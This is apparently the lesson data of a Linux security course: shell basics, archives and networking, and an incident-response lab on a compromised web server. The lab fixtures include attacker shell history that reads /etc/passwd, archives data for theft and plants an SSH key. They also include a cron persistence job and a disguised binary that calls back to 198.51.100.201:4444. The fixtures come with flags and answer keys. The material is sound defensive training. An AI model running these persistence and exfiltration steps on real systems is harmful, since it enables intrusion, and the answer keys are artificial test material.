success. Everything else is some kind of failure."}],walk:`<ol>
<li><code>PORT=8443</code>, then <code>echo $PORT</code></li>
<li><code>env</code>: the variable is PATH.</li>
<li><code>export PORT</code></li>
<li><code>ls /nope</code>, then <code>echo $?</code>: 2</li>
<li><code>echo &quot;alias logs=&#39;cd /var/log&#39;&quot; &gt;&gt; ~/.bashrc</code>, then <code>source ~/.bashrc</code></li>
<li><code>nano hello.sh</code>, two lines: <code>#!/bin/bash</code> and <code>echo &quot;Hello, $1&quot;</code>. Then <code>chmod +x hello.sh</code> and <code>./hello.sh Mira</code></li>
<li><code>nano count.sh</code> with the line <code>grep -L &#39;all quiet&#39; reports/*.txt | wc -l</code>. Then <code>bash count.sh</code></li>
<li><code>nano check.sh</code> with a <code>for</code> loop over <code>$(cat servers.txt)</code> and an <code>if ping -c 1</code>. Then <code>bash check.sh</code></li>
<li><code>bash -x hello.sh Mira</code></li>
<li><code>mkdir bin</code>, <code>mv hello.sh bin/</code>, <code>export PATH=&quot;$HOME/bin:$PATH&quot;</code>, <code>hello.sh Mira</code></li>
</ol>
`,lessonHtml:`<h2>What you&#39;ll learn</h2>
<ul>
<li>How the shell stores and passes on values</li>
<li>How to keep your own settings</li>
<li>How to turn commands you repeat into a program</li>
</ul>
<h2>Variables</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Write</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>NAME=Mira</code></td>
<td>Set. No spaces</td>
</tr>
<tr>
<td><code>echo &quot;$NAME&quot;</code></td>
<td>Read</td>
</tr>
<tr>
<td><code>export NAME</code></td>
<td>Pass it on to programs you start</td>
</tr>
<tr>
<td><code>unset NAME</code></td>
<td>Remove</td>
</tr>
<tr>
<td><code>env</code>, <code>printenv</code></td>
<td>List what is exported</td>
</tr>
<tr>
<td><code>read NAME</code></td>
<td>Ask the user</td>
</tr>
<tr>
<td><code>$(( 2 + 3 ))</code></td>
<td>Calculate</td>
</tr>
<tr>
<td><code>printf &quot;%s\\n&quot; &quot;$NAME&quot;</code></td>
<td>Print with exact formatting</td>
</tr>
</tbody></table></div>
<p>Important ones: <code>HOME</code>, <code>USER</code>, <code>PATH</code>, <code>PWD</code>, <code>SHELL</code>, <code>PS1</code> (your prompt).</p>
<p><strong>Quotes matter.</strong> <code>&quot;$NAME&quot;</code> puts the value in. <code>&#39;$NAME&#39;</code> prints the letters exactly as written.</p>
<h2>Settings that stay</h2>
<p><code>~/.bashrc</code> runs every time you open a shell. Put aliases, variables and <code>PATH</code> changes there, then run <code>source ~/.bashrc</code> to load it now. Attackers know this file too: a line hidden in it runs every time you log in.</p>
<p>An <strong>alias</strong> is a short name: <code>alias ll=&#39;ls -la&#39;</code>. <code>type ll</code> shows what a name really is, and <code>unalias ll</code> removes it.</p>
<h2>A script</h2>
<pre><code class="language-bash">#!/bin/bash
# greet somebody
if [ -z &quot;$1&quot; ]; then
    echo &quot;Who?&quot;
    exit 1
fi
echo &quot;Hello, $1&quot;
</code></pre>
<p>The first line, the <strong>shebang</strong>, says which program should read the rest. <code>chmod +x</code> makes it runnable, and <code>./</code> tells the shell to look in this folder.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Inside a script</th>
<th>Is</th>
</tr>
</thead>
<tbody><tr>
<td><code>$1</code>, <code>$2</code></td>
<td>Arguments</td>
</tr>
<tr>
<td><code>$#</code></td>
<td>How many</td>
</tr>
<tr>
<td><code>&quot;$@&quot;</code></td>
<td>All of them</td>
</tr>
<tr>
<td><code>$0</code></td>
<td>The script&#39;s own name</td>
</tr>
<tr>
<td><code>$?</code></td>
<td>Exit code of the last command</td>
</tr>
</tbody></table></div>
<h2>Deciding</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Test</th>
<th>True when</th>
</tr>
</thead>
<tbody><tr>
<td><code>[ -f a ]</code>, <code>[ -d a ]</code></td>
<td>It is a file, a folder</td>
</tr>
<tr>
<td><code>[ -z &quot;$a&quot; ]</code></td>
<td>It is empty</td>
</tr>
<tr>
<td><code>[ &quot;$a&quot; = &quot;$b&quot; ]</code></td>
<td>Texts are equal</td>
</tr>
<tr>
<td><code>[ &quot;$a&quot; -gt 5 ]</code></td>
<td>Number is greater. Also <code>-lt</code>, <code>-eq</code>, <code>-ne</code></td>
</tr>
<tr>
<td><code>if command; then</code></td>
<td>The command worked</td>
</tr>
</tbody></table></div>
<p><code>[ ... ]</code> is a command too. Its other name is <code>test</code>, and <code>man test</code> lists every check.</p>
<h2>Repeating</h2>
<pre><code class="language-bash">for f in reports/*.txt; do
    echo &quot;$f has $(wc -l &lt; &quot;$f&quot;) lines&quot;
done

while read -r name; do
    echo &quot;server: $name&quot;
done &lt; servers.txt

for i in $(seq 1 5); do echo &quot;try $i&quot;; done
</code></pre>
<h2>Good habits</h2>
<ul>
<li><code>bash -x script.sh</code> prints every step.</li>
<li><code>set -e</code> at the top stops at the first error.</li>
<li>Quote every variable.</li>
<li>Never put a password in a script.</li>
</ul>
<h2>Further reading</h2>
<ul>
<li><a href="https://www.shellcheck.net/" target="_blank" rel="noopener noreferrer">ShellCheck, finds mistakes in scripts</a></li>
<li><a href="https://attack.mitre.org/techniques/T1546/004/" target="_blank" rel="noopener noreferrer">MITRE ATT&amp;CK T1546.004: Unix Shell Configuration Modification</a></li>
</ul>
`,module:"02-linux-101"},{schema_version:1,id:"12-archives-packages-network",title:"Archives, packages and the network",summary:"Pack and unpack anything, install software safely, and move data between machines.",track:"core",difficulty:"intermediate",estimated_minutes:30,tags:["linux","tar","apt","ssh","curl"],objectives:["Create and open archives","Install and inspect packages","Check the network, fetch files and use ssh"],standards:{mitre_attack:["T1560.001","T1105","T1021.004","T1016","T1049"]},lesson:"lesson.md",desktop:{machine:"linux",apps:["terminal","files","guide"],open:["terminal"],world:{missing:["htop","jq","nmap"]},files:[{path:"/home/learner/project/README.md",content:`# berth display
`},{path:"/home/learner/project/app.py",content:`print('berth 4: clear')
`},{path:"/home/learner/project/data/tides.csv",content:`time,metres
04:12,1.1
10:31,4.6
16:40,1.0
22:58,4.4
`}]},checks:[{id:"tar",title:"Pack the folder `project` into `project.tar.gz`",detail:"`tar -czf archive folder`. Create, zip, file.",type:"simulated_state",condition:"exists(/home/learner/project.tar.gz) && typed(/^tar /)",titleHtml:"Pack the folder <code>project</code> into <code>project.tar.gz</code>",detailHtml:"<code>tar -czf archive folder</code>. Create, zip, file."},{id:"list",title:"List what is inside without unpacking it",detail:"Always look before you unpack somebody else's archive.",type:"simulated_state",condition:"typed(/^tar -?\\w*t\\w* /) || typed(/^tar --list/)",titleHtml:"List what is inside without unpacking it",detailHtml:"Always look before you unpack somebody else&#39;s archive."},{id:"untar",title:"Unpack it into a new folder called `restored`",detail:"The folder must exist first. `-C` chooses where to unpack.",type:"simulated_state",condition:"exists(/home/learner/restored/project/data/tides.csv)",titleHtml:"Unpack it into a new folder called <code>restored</code>",detailHtml:"The folder must exist first. <code>-C</code> chooses where to unpack."},{id:"gz",title:"Compress a copy of `notes.txt` with `gzip`, and read it with `zcat` without unpacking",type:"simulated_state",condition:"typed(/^(zcat|gunzip -c|gzip -\\w*c\\w*d?) /) && ran(gzip)",titleHtml:"Compress a copy of <code>notes.txt</code> with <code>gzip</code>, and read it with <code>zcat</code> without unpacking"},{id:"apt",title:"Update the package list and install `htop`",detail:"Changing the system needs `sudo`. The password is shellschool.",type:"simulated_state",condition:"exists(/usr/bin/htop) && typed(/apt(-get)? update/)",titleHtml:"Update the package list and install <code>htop</code>",detailHtml:"Changing the system needs <code>sudo</code>. The password is shellschool."},{id:"ip",title:"What is this computer's address on `eth0`?",detail:"`ip a`",type:"answer_submitted",prompt:"IP address",accept:["10.20.4.17","10.20.4.17/24"],titleHtml:"What is this computer&#39;s address on <code>eth0</code>?",detailHtml:"<code>ip a</code>"},{id:"ss",title:"One service listens only on this computer itself, not on the network. Which port?",detail:"`ss -tlnp`. The address 127.0.0.1 can only be reached from inside.",type:"answer_submitted",prompt:"Port",accept:["8712"],titleHtml:"One service listens only on this computer itself, not on the network. Which port?",detailHtml:"<code>ss -tlnp</code>. The address 127.0.0.1 can only be reached from inside."},{id:"dns",title:"Which address does `web01.harbourline.lab` have?",detail:"`dig +short`, `host` or `nslookup`",type:"answer_submitted",prompt:"IP address",accept:["10.20.4.20"],titleHtml:"Which address does <code>web01.harbourline.lab</code> have?",detailHtml:"<code>dig +short</code>, <code>host</code> or <code>nslookup</code>"},{id:"curl",title:"Ask the API for its status. Which depot is degraded?",detail:"`curl http://api.harbourline.lab/v2/status`",type:"answer_submitted",prompt:"Depot",accept:["east"],titleHtml:"Ask the API for its status. Which depot is degraded?",detailHtml:"<code>curl http://api.harbourline.lab/v2/status</code>"},{id:"wget",title:"Download `http://intranet.harbourline.lab/tools/checklist.txt`",detail:"`wget`, or `curl -O`",type:"simulated_state",condition:"exists(/home/learner/checklist.txt)",titleHtml:"Download <code>http://intranet.harbourline.lab/tools/checklist.txt</code>",detailHtml:"<code>wget</code>, or <code>curl -O</code>"},{id:"ssh",title:"Log in to `backup01` with ssh, look at `/backups`, and come back",detail:"`ssh learner@backup01`. Say yes to the fingerprint. The password is shellschool.",type:"simulated_state",condition:"ssh && left",titleHtml:"Log in to <code>backup01</code> with ssh, look at <code>/backups</code>, and come back",detailHtml:"<code>ssh learner@backup01</code>. Say yes to the fingerprint. The password is shellschool."},{id:"scp",title:"Copy `project.tar.gz` to your home on `backup01`",detail:"`scp file user@host:` and do not forget the colon.",type:"simulated_state",condition:"scp-up",titleHtml:"Copy <code>project.tar.gz</code> to your home on <code>backup01</code>",detailHtml:"<code>scp file user@host:</code> and do not forget the colon."}],flags:[],hints:[{unlocks_after_seconds:50,cost_points:5,text:"`tar -czf project.tar.gz project`, `tar -tzf project.tar.gz`, `mkdir restored`, `tar -xzf project.tar.gz -C restored`.",html:"<code>tar -czf project.tar.gz project</code>, <code>tar -tzf project.tar.gz</code>, <code>mkdir restored</code>, <code>tar -xzf project.tar.gz -C restored</code>."},{unlocks_after_seconds:120,cost_points:5,text:"`cp notes.txt n.txt`, `gzip n.txt`, `zcat n.txt.gz`. Then `sudo apt update` and `sudo apt install htop`.",html:"<code>cp notes.txt n.txt</code>, <code>gzip n.txt</code>, <code>zcat n.txt.gz</code>. Then <code>sudo apt update</code> and <code>sudo apt install htop</code>."},{unlocks_after_seconds:200,cost_points:10,text:"`ssh learner@backup01`, `ls /backups`, `exit`, then `scp project.tar.gz learner@backup01:`.",html:"<code>ssh learner@backup01</code>, <code>ls /backups</code>, <code>exit</code>, then <code>scp project.tar.gz learner@backup01:</code>."}],quiz:[{id:"q1",prompt:"What do the letters in `tar -xzf` mean?",options:["Exclude, zip, folder","Execute, zero, force","Extract, gzip, file","Nothing"],correct:2,explanation:"`c` creates, `t` lists and `x` extracts.",promptHtml:"What do the letters in <code>tar -xzf</code> mean?",optionsHtml:["Exclude, zip, folder","Execute, zero, force","Extract, gzip, file","Nothing"],explHtml:"<code>c</code> creates, <code>t</code> lists and <code>x</code> extracts."},{id:"q2",prompt:"The first time you ssh to a server it shows a fingerprint. Why?",options:["So you can check that you are talking to the right server","It is your password","To slow you down","It is decoration"],correct:0,explanation:"If the fingerprint changes later ssh warns you. Someone could be in the middle.",promptHtml:"The first time you ssh to a server it shows a fingerprint. Why?",optionsHtml:["So you can check that you are talking to the right server","It is your password","To slow you down","It is decoration"],explHtml:"If the fingerprint changes later ssh warns you. Someone could be in the middle."},{id:"q3",prompt:"A website tells you to run `curl https://... | sudo bash`. What is the risk?",options:["You run unknown code as root without reading it","None","It only works once","It uses a lot of data"],correct:0,explanation:"Download it, read it, then decide.",promptHtml:"A website tells you to run <code>curl https://... | sudo bash</code>. What is the risk?",optionsHtml:["You run unknown code as root without reading it","None","It only works once","It uses a lot of data"],explHtml:"Download it, read it, then decide."},{id:"q4",prompt:"A service listens on 0.0.0.0. What does that mean?",options:["It is off","It accepts connections on every network address of the computer","Only local programs can reach it","It has no address"],correct:1,explanation:"If only this computer needs it then bind it to 127.0.0.1.",promptHtml:"A service listens on 0.0.0.0. What does that mean?",optionsHtml:["It is off","It accepts connections on every network address of the computer","Only local programs can reach it","It has no address"],explHtml:"If only this computer needs it then bind it to 127.0.0.1."}],walk:`<ol>
<li><code>tar -czf project.tar.gz project</code></li>
<li><code>tar -tzf project.tar.gz</code></li>
<li><code>mkdir restored</code>, <code>tar -xzf project.tar.gz -C restored</code></li>
<li><code>cp notes.txt n.txt</code>, <code>gzip n.txt</code>, <code>zcat n.txt.gz</code></li>
<li><code>sudo apt update</code>, <code>sudo apt install htop</code></li>
<li><code>ip a</code>: 10.20.4.17</li>
<li><code>ss -tlnp</code>: 8712</li>
<li><code>dig +short web01.harbourline.lab</code>: 10.20.4.20</li>
<li><code>curl http://api.harbourline.lab/v2/status</code>: east</li>
<li><code>wget http://intranet.harbourline.lab/tools/checklist.txt</code></li>
<li><code>ssh learner@backup01</code>, <code>ls /backups</code>, <code>exit</code></li>
<li><code>scp project.tar.gz learner@backup01:</code></li>
</ol>
`,lessonHtml:`<h2>What you&#39;ll learn</h2>
<ul>
<li>The one tar command everybody forgets, and how to remember it</li>
<li>Where software comes from on Linux</li>
<li>How to look at the network and move files over it</li>
</ul>
<h2>Archives</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>tar -czf a.tar.gz folder</code></td>
<td><strong>C</strong>reate, g<strong>z</strong>ip, <strong>f</strong>ile</td>
</tr>
<tr>
<td><code>tar -tzf a.tar.gz</code></td>
<td>Lis<strong>t</strong></td>
</tr>
<tr>
<td><code>tar -xzf a.tar.gz -C dir</code></td>
<td>E<strong>x</strong>tract, into dir</td>
</tr>
<tr>
<td><code>gzip f</code>, <code>gunzip f.gz</code></td>
<td>Compress and unpack one file</td>
</tr>
<tr>
<td><code>zcat f.gz</code></td>
<td>Read a compressed file</td>
</tr>
<tr>
<td><code>zip -r a.zip folder</code>, <code>unzip a.zip</code></td>
<td>The format Windows users expect</td>
</tr>
</tbody></table></div>
<p><code>tar</code> puts many files into one. <code>gzip</code> makes one file smaller. <code>.tar.gz</code> is both.</p>
<p>List an unknown archive before you open it. A hostile one can hold paths like <code>../../etc/</code>, or thousands of files.</p>
<h2>Packages</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>sudo apt update</code></td>
<td>Refresh the list of what exists</td>
</tr>
<tr>
<td><code>sudo apt upgrade</code></td>
<td>Install newer versions of what you have</td>
</tr>
<tr>
<td><code>sudo apt install x</code></td>
<td>Install</td>
</tr>
<tr>
<td><code>sudo apt remove x</code></td>
<td>Remove</td>
</tr>
<tr>
<td><code>apt search x</code>, <code>apt show x</code></td>
<td>Look for packages, read about one</td>
</tr>
<tr>
<td><code>dpkg -l</code>, <code>dpkg -S /path</code></td>
<td>List what is installed, find which package owns a file</td>
</tr>
</tbody></table></div>
<p>Packages are <strong>signed</strong>, so nobody can swap them on the way to you. A script from a random web page has no such protection.</p>
<h2>Looking at the network</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Answers</th>
</tr>
</thead>
<tbody><tr>
<td><code>ip a</code></td>
<td>What are my addresses?</td>
</tr>
<tr>
<td><code>ip route</code></td>
<td>Where do packets go?</td>
</tr>
<tr>
<td><code>ping -c 3 host</code></td>
<td>Does it answer?</td>
</tr>
<tr>
<td><code>traceroute host</code></td>
<td>Which way do packets take?</td>
</tr>
<tr>
<td><code>dig +short name</code>, <code>host name</code></td>
<td>Which address does this name have?</td>
</tr>
<tr>
<td><code>ss -tuln</code></td>
<td>What is listening here? <code>-p</code> shows the program</td>
</tr>
</tbody></table></div>
<h2>Moving data</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>curl url</code></td>
<td>Prints it. <code>-O</code> saves, <code>-I</code> only headers, <code>-L</code> follows redirects</td>
</tr>
<tr>
<td><code>wget url</code></td>
<td>Downloads a file</td>
</tr>
<tr>
<td><code>ssh user@host</code></td>
<td>A shell on another computer, encrypted</td>
</tr>
<tr>
<td><code>ssh user@host cmd</code></td>
<td>Runs one command there</td>
</tr>
<tr>
<td><code>scp f user@host:</code></td>
<td>Copies a file there</td>
</tr>
<tr>
<td><code>scp user@host:f .</code></td>
<td>Copies a file here</td>
</tr>
</tbody></table></div>
<p>Everything after the colon in <code>scp</code> is a path on the other computer.</p>
<h2>Further reading</h2>
<ul>
<li><a href="https://www.openssh.com/manual.html" target="_blank" rel="noopener noreferrer">OpenSSH manual pages</a></li>
<li><a href="https://attack.mitre.org/techniques/T1021/004/" target="_blank" rel="noopener noreferrer">MITRE ATT&amp;CK T1021.004: SSH</a></li>
</ul>
`,module:"02-linux-101"},{schema_version:1,id:"13-the-break-in",title:"Case file: the break-in on web01",summary:"Somebody got into the web server last night. Follow the trail, throw them out and write the report.",track:"core",difficulty:"intermediate",estimated_minutes:45,tags:["incident-response","log-analysis","web-shell","persistence","capstone"],objectives:["Build a timeline from logs","Find and remove persistence","Report findings with evidence"],standards:{mitre_attack:["T1110.001","T1078","T1505.003","T1053.003","T1098.004","T1560.001","T1041"],nist:["SP 800-61r3","SP 800-86"]},lesson:"lesson.md",desktop:{machine:"linux",world:{host:"web01",ip:"10.20.4.20",compromised:!0},apps:["terminal","report","files","editor","guide"],open:["terminal"],banner:!1,notify:{title:"Ticket 2304: strange traffic from web01",body:"From Priya: web01 sent 4.8 MB to an address we do not know at 02:26. Nobody was working. Your turn.",icon:"report"},files:[{path:"/srv/www/site/index.html",owner:"deploy",group:"www-data",content:`<h1>Harbourline Logistics</h1>
`,age:20},{path:"/srv/www/site/upload.php",owner:"deploy",group:"www-data",content:`<?php /* photo upload form. Accepts any file type. TODO: check the type */ ?>
`,age:20},{path:"/srv/www/site/uploads/berth4.jpg",owner:"www-data",binary:!0,content:"ÿØÿà\0JFIF\0%NOISE4%",age:9},{path:"/srv/www/site/uploads/.thumbs.php",owner:"www-data",content:`<?php /* Simulated web shell. The real thing runs whatever command arrives in a hidden field.
   The working code is left out on purpose. */ ?>
`,age:.29},{path:"/srv/www/site/uploads/export.tar.gz",owner:"www-data",binary:!0,content:"\b\0%NOISE7%%NOISE8%",age:.285},{path:"/home/deploy/.ssh",dir:!0,owner:"deploy",mode:"700",age:.3},{path:"/home/deploy/.ssh/authorized_keys",owner:"deploy",mode:"600",content:`ssh-ed25519 AAAAC3NzaSIMULATEDkeyForTheBuildServer deploy@build01
ssh-ed25519 AAAAC3NzaSIMULATEDkeyThatNobodyKnows nobody@nowhere
`,age:.295},{path:"/home/deploy/.bash_history",owner:"deploy",mode:"600",content:`id
uname -a
ls -la /srv/www/site
cat /etc/passwd
tar -czf /srv/www/site/uploads/export.tar.gz /srv/share
echo 'ssh-ed25519 AAAA... nobody@nowhere' >> ~/.ssh/authorized_keys
mkdir /tmp/.x
exit
`,age:.284},{path:"/etc/cron.d/logcheck",owner:"root",content:`# check logs every five minutes
*/5 * * * * deploy /tmp/.x/kworker >/dev/null 2>&1
`,age:.29},{path:"/tmp/.x/kworker",owner:"deploy",mode:"755",binary:!0,content:"ELF\0\0\0\0\0%NOISE9%\0connect\x00198.51.100.201:4444\0SHELLSCHOOL{not_a_kernel_thread}\0%NOISE10%",age:.29}],procs:[{pid:40188,user:"deploy",name:"kworker",cmd:"/tmp/.x/kworker",cpu:3.1,mem:.4,rss:16800,vsz:71200,start:"02:25",time:"0:31"}],conns:[{proto:"tcp",local:"10.20.4.20:51812",peer:"198.51.100.201:4444",name:"kworker",pid:40188}]},report:{title:"Incident report, ticket 2304",intro:"Answer from the evidence on web01. Times are in UTC.",fields:[{label:"Address of the attacker",accept:["198.51.100.201"],wrong:"Many addresses fail. Only one gets in with a password."},{label:"Account they logged in with",accept:["deploy"],wrong:"Search auth.log for Accepted password."},{label:"How many failed passwords came from that address between 02:00 and 03:00",accept:["38"],wrong:"grep the address and Failed password, then only lines that start with Nov 18 02."},{label:"Name of the web shell",help:"The file that took commands through the website.",accept:[".thumbs.php","thumbs.php","/thumbs\\.php$/"],wrong:"Look at what the address requested in the web log."},{label:"File they downloaded with the data",accept:["export.tar.gz","/export\\.tar\\.gz$/"],wrong:"The last request from that address in the web log."},{label:"Folder that was in it",help:"The attacker's shell history shows the command.",accept:["/srv/share","srv/share"],wrong:"Read /home/deploy/.bash_history with sudo."},{label:"How the hidden program restarts",options:["A line in .bashrc","A cron job called logcheck","A systemd service","It does not"],accept:["A cron job called logcheck"],wrong:"Look for new files under /etc."},{label:"How they could log in again without a password",options:["A new user","An SSH key in authorized_keys","A weak root password","They could not"],accept:["An SSH key in authorized_keys"],wrong:"Look in the .ssh folder of the account."},{label:"What would have stopped the first step",options:["A faster CPU","Keys only or limits on login attempts","A longer host name","More disk space"],accept:["Keys only or limits on login attempts"],wrong:"They guessed a password by trying many."}],success:"Your report has a timeline, evidence and a fix. That is what separates a hunch from an investigation.",flag:"SHELLSCHOOL{case_closed_web01}"},checks:[{id:"ev",title:"Before anything else, copy `auth.log` and the nginx `access.log` into a folder `evidence` in your home",detail:"Then make checksums of the copies with `sha256sum`.",type:"simulated_state",condition:"exists(/home/learner/evidence/auth.log) && exists(/home/learner/evidence/access.log) && ran(sha256sum)",titleHtml:"Before anything else, copy <code>auth.log</code> and the nginx <code>access.log</code> into a folder <code>evidence</code> in your home",detailHtml:"Then make checksums of the copies with <code>sha256sum</code>."},{id:"in",title:"Find the successful password login. At what time was it?",detail:"Hours and minutes are enough.",type:"answer_submitted",prompt:"Time, like 14:05",accept:["02:02","/^0?2:02(:\\d\\d)?( utc)?$/"],titleHtml:"Find the successful password login. At what time was it?",detailHtml:"Hours and minutes are enough."},{id:"web",title:"See everything that address did on the website",detail:"Search the web log for the attacker's address.",type:"simulated_state",condition:"typed(/198\\.51\\.100\\.201.*access\\.log/)",titleHtml:"See everything that address did on the website",detailHtml:"Search the web log for the attacker&#39;s address."},{id:"proc",title:"A process pretends to be part of the kernel. What is its process ID?",detail:"Real kernel threads have names in square brackets and no file on disk.",type:"answer_submitted",prompt:"PID",accept:["40188"],titleHtml:"A process pretends to be part of the kernel. What is its process ID?",detailHtml:"Real kernel threads have names in square brackets and no file on disk."},{id:"flag",title:"Look inside that program without running it",type:"flag_submitted",flag_id:"flag-1",titleHtml:"Look inside that program without running it"},{id:"kill",title:"Stop it, and remove the job that starts it again",detail:"Use `sudo`. The password is shellschool.",type:"simulated_state",condition:"noproc(kworker) && gone(/etc/cron.d/logcheck)",titleHtml:"Stop it, and remove the job that starts it again",detailHtml:"Use <code>sudo</code>. The password is shellschool."},{id:"shell",title:"Remove the web shell and the hidden program",type:"simulated_state",condition:"gone(/srv/www/site/uploads/.thumbs.php) && gone(/tmp/.x/kworker)",titleHtml:"Remove the web shell and the hidden program"},{id:"keys",title:"Remove the unknown key from the account, and leave the good one",type:"simulated_state",condition:"has(/home/deploy/.ssh/authorized_keys, /build01/) && !has(/home/deploy/.ssh/authorized_keys, /nowhere/)",titleHtml:"Remove the unknown key from the account, and leave the good one"},{id:"pw",title:"Give the account `deploy` a new password",detail:"Eight characters or more. `sudo passwd deploy`",type:"simulated_state",condition:"passwd-set",titleHtml:"Give the account <code>deploy</code> a new password",detailHtml:"Eight characters or more. <code>sudo passwd deploy</code>"},{id:"rep",title:"Submit the incident report",type:"simulated_state",condition:"report.ok",titleHtml:"Submit the incident report"}],flags:[{id:"flag-1",value:"SHELLSCHOOL{not_a_kernel_thread}",points:100,awarded_for:"Unmasking a disguised process"}],hints:[{unlocks_after_seconds:90,cost_points:5,text:"`grep 'Accepted password' /var/log/auth.log` shows the one login that matters. Normal staff use keys, and their lines say publickey.",html:"<code>grep &#39;Accepted password&#39; /var/log/auth.log</code> shows the one login that matters. Normal staff use keys, and their lines say publickey."},{unlocks_after_seconds:200,cost_points:5,text:"`grep 198.51.100.201 /var/log/nginx/access.log`, `ps aux | grep kworker`, `sudo find /etc /srv /tmp /home -type f -mtime -1`.",html:"<code>grep 198.51.100.201 /var/log/nginx/access.log</code>, <code>ps aux | grep kworker</code>, <code>sudo find /etc /srv /tmp /home -type f -mtime -1</code>."},{unlocks_after_seconds:330,cost_points:10,text:"`strings /tmp/.x/kworker`. `sudo kill 40188`, `sudo rm /etc/cron.d/logcheck /tmp/.x/kworker /srv/www/site/uploads/.thumbs.php`. `sudo sed -i '/nowhere/d' /home/deploy/.ssh/authorized_keys`. `sudo passwd deploy`.",html:"<code>strings /tmp/.x/kworker</code>. <code>sudo kill 40188</code>, <code>sudo rm /etc/cron.d/logcheck /tmp/.x/kworker /srv/www/site/uploads/.thumbs.php</code>. <code>sudo sed -i &#39;/nowhere/d&#39; /home/deploy/.ssh/authorized_keys</code>. <code>sudo passwd deploy</code>."}],quiz:[{id:"q1",prompt:"Why copy the logs before you clean up?",options:["To save space","Copies are easier to read","It is faster","Cleaning changes the system, and the attacker may still be able to delete the originals"],correct:3,explanation:"Evidence first. The checksum shows later that nobody changed your copy.",promptHtml:"Why copy the logs before you clean up?",optionsHtml:["To save space","Copies are easier to read","It is faster","Cleaning changes the system, and the attacker may still be able to delete the originals"],explHtml:"Evidence first. The checksum shows later that nobody changed your copy."},{id:"q2",prompt:"You killed the process and changed the password. Are you done?",options:["Yes","Only if the logs are empty","Only if you restart","No, the SSH key and the cron job still let them back in"],correct:3,explanation:"Attackers leave several ways back. Find all of them before you close any of them loudly.",promptHtml:"You killed the process and changed the password. Are you done?",optionsHtml:["Yes","Only if the logs are empty","Only if you restart","No, the SSH key and the cron job still let them back in"],explHtml:"Attackers leave several ways back. Find all of them before you close any of them loudly."},{id:"q3",prompt:"Would you trust web01 again after this lab?",options:["After a restart","On a real case you would rebuild it from a clean image, because you cannot prove you found everything","Only on weekdays","Yes fully"],correct:1,explanation:"Cleaning is a good exercise. Rebuilding is good practice.",promptHtml:"Would you trust web01 again after this lab?",optionsHtml:["After a restart","On a real case you would rebuild it from a clean image, because you cannot prove you found everything","Only on weekdays","Yes fully"],explHtml:"Cleaning is a good exercise. Rebuilding is good practice."},{id:"q4",prompt:"What was the root mistake that let the web shell in?",options:["The photo was too big","The server was too fast","The logs were too long","The site accepted any file type and ran it"],correct:3,explanation:"Check uploads and store them where nothing is executed.",promptHtml:"What was the root mistake that let the web shell in?",optionsHtml:["The photo was too big","The server was too fast","The logs were too long","The site accepted any file type and ran it"],explHtml:"Check uploads and store them where nothing is executed."}],walk:`<ol>
<li><code>mkdir evidence</code>, <code>cp /var/log/auth.log /var/log/nginx/access.log evidence/</code>, <code>cd evidence</code>, <code>sha256sum *</code></li>
<li><code>grep &#39;Accepted password&#39; auth.log</code>: deploy, from 198.51.100.201.</li>
<li><code>grep 198.51.100.201 auth.log | grep &#39;Nov 18 02&#39; | grep -c Failed</code>: 38</li>
<li><code>grep 198.51.100.201 access.log</code>: upload.php, then .thumbs.php, then export.tar.gz.</li>
<li><code>sudo cat /home/deploy/.bash_history</code>: they packed /srv/share.</li>
<li><code>ps aux | grep kworker</code>: 40188, from /tmp/.x. Then <code>strings /tmp/.x/kworker</code></li>
<li><code>sudo find /etc -type f -mtime -1</code>: /etc/cron.d/logcheck</li>
<li><code>sudo kill 40188</code>, then <code>sudo rm /etc/cron.d/logcheck /tmp/.x/kworker /srv/www/site/uploads/.thumbs.php</code></li>
<li><code>sudo sed -i &#39;/nowhere/d&#39; /home/deploy/.ssh/authorized_keys</code></li>
<li><code>sudo passwd deploy</code></li>
<li>Open Incident Report and fill it in.</li>
</ol>
`,lessonHtml:`<h2>The situation</h2>
<p>At 02:26 UTC, web01 sent 4.8 MB to an address nobody knows. The night shift was asleep. The website still works, and that is what worries Priya.</p>
<p>This is the final lab of Linux 101. It uses almost everything you have learned, and it is close to how a real first look at a hacked server goes.</p>
<h2>A plan</h2>
<ol>
<li><strong>Preserve.</strong> Copy the logs and make checksums. From now on, work on the copies.</li>
<li><strong>Find the way in.</strong> Who logged in, from where, and how?</li>
<li><strong>Follow them.</strong> What did that address do next?</li>
<li><strong>Find what stayed.</strong> Processes, scheduled jobs, keys, new files.</li>
<li><strong>Remove it all at once.</strong> Half a clean-up tells the attacker you are awake.</li>
<li><strong>Report.</strong> What happened, how you know, what to fix.</li>
</ol>
<h2>Where attackers hide on Linux</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Place</th>
<th>Look with</th>
</tr>
</thead>
<tbody><tr>
<td>Scheduled jobs</td>
<td><code>ls -la /etc/cron*</code>, <code>crontab -l</code></td>
</tr>
<tr>
<td>SSH keys</td>
<td><code>~/.ssh/authorized_keys</code> of every user</td>
</tr>
<tr>
<td>Shell settings</td>
<td><code>.bashrc</code>, <code>.profile</code></td>
</tr>
<tr>
<td>Temporary folders</td>
<td><code>ls -la /tmp /var/tmp /dev/shm</code></td>
</tr>
<tr>
<td>Web folders</td>
<td>New <code>.php</code> files, names with a dot</td>
</tr>
<tr>
<td>Processes</td>
<td><code>ps aux</code>, <code>pstree</code>, <code>ss -tnp</code></td>
</tr>
<tr>
<td>Services</td>
<td><code>/etc/systemd/system</code></td>
</tr>
</tbody></table></div>
<p><code>find /etc /srv /home /tmp -type f -mtime -1</code> lists what changed in the last day. It is often the best question you can ask.</p>
<h2>Brute force</h2>
<p>Guessing passwords by trying many is called <strong>brute force</strong>. In the log it is a long row of <code>Failed password</code>, very close together. Look for the one line where it stops failing.</p>
<p>Stop it with SSH keys only (<code>PasswordAuthentication no</code>), limits on attempts, and long passwords.</p>
<h2>Web shells</h2>
<p>A <strong>web shell</strong> is a small script an attacker puts on a website. Visit the page, and it runs commands on the server. It got here through an upload form that accepts any file.</p>
